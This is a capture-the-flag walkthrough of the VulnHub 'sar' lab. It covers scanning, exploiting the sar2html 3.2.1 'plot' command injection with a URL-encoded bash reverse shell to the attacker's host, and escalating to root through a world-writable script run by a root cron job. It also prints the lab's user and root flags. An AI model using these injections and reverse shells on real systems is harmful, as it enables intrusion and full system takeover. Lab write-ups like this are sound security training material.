---
date: 2025-02-09T13:42:09+08:00
title : 'VulnHub-sar'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ nmap -sVC -O 192.168.1.68 -p 80 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
MAC Address: 08:00:27:B5:4E:F4 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop

$ gobuster dir -u http://192.168.1.68/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,zip
/index.html           (Status: 200) [Size: 10918]
/robots.txt           (Status: 200) [Size: 9]

$ curl -L http://192.168.1.68/robots.txt
sar2HTML
```

![截图 1](assets/001.png)

```text
$ searchsploit sar2HTML
--------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                             |  Path
--------------------------------------------------------------------------- ---------------------------------
sar2html 3.2.1 - 'plot' Remote Code Execution                              | php/webapps/49344.py
Sar2HTML 3.2.1 - Remote Command Execution                                  | php/webapps/47204.txt
--------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results

$ searchsploit -m 47204
$ cat 47204.txt
# Exploit Title: sar2html Remote Code Execution
# Date: 01/08/2019
# Exploit Author: Furkan KAYAPINAR
# Vendor Homepage:https://github.com/cemtan/sar2html
# Software Link: https://sourceforge.net/projects/sar2html/
# Version: 3.2.1
# Tested on: Centos 7

In web application you will see index.php?plot url extension.

http://<ipaddr>/index.php?plot=;<command-here> will execute
the command you entered. After command injection press "select # host" then your command's
output will appear bottom side of the scroll screen.
```

![截图 2](assets/002.png)

```text
$ curl 'http://192.168.1.68/sar2HTML/index.php?plot=;bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.1.32%2F1234%200%3E%261%22'

$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.68] 49438
bash: cannot set terminal process group (885): Inappropriate ioctl for device
bash: no job control in this shell
www-data@sar:/var/www/html/sar2HTML$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

www-data@sar:/var/www/html/sar2HTML/sarFILE/secure$ cat /etc/crontab
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# m h dom mon dow user  command
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
#
*/5  *    * * *   root    cd /var/www/html/ && sudo ./finally.sh

www-data@sar:/var/www/html$ ls -la
total 40
drwxr-xr-x 3 www-data www-data  4096 Oct 21  2019 .
drwxr-xr-x 4 www-data www-data  4096 Oct 21  2019 ..
-rwxr-xr-x 1 root     root        22 Oct 20  2019 finally.sh
-rw-r--r-- 1 www-data www-data 10918 Oct 20  2019 index.html
-rw-r--r-- 1 www-data www-data    21 Oct 20  2019 phpinfo.php
-rw-r--r-- 1 root     root         9 Oct 21  2019 robots.txt
drwxr-xr-x 4 www-data www-data  4096 Oct 20  2019 sar2HTML
-rwxrwxrwx 1 www-data www-data    30 Oct 21  2019 write.sh

www-data@sar:/var/www/html$ cat finally.sh
#!/bin/sh

./write.sh

www-data@sar:/var/www/html$ echo 'bash -c "bash -i >& /dev/tcp/192.168.1.32/6666 0>&1"'

www-data@sar:/var/www/html$ cat write.sh
bash -c "bash -i >& /dev/tcp/192.168.1.32/6666 0>&1"

$ nc -lvnp 6666
listening on [any] 6666 ...

$ nc -lvnp 6666
listening on [any] 6666 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.68] 55556
bash: cannot set terminal process group (4666): Inappropriate ioctl for device
bash: no job control in this shell
root@sar:/var/www/html# id
uid=0(root) gid=0(root) groups=0(root)

root@sar:/home/love# find / -name user.txt
/home/love/Desktop/user.txt

root@sar:/home/love# cat /home/love/Desktop/user.txt
427a7e47deb4a8649c7cab38df232b52

root@sar:~# cat root.txt
66f93d6b2ca96c9ad78a8a9ba0008e99
```

原页链接（显示文字与地址不同）

```text
http://%3cipaddr%3e/index.php?plot=;%3ccommand-here%3e
```
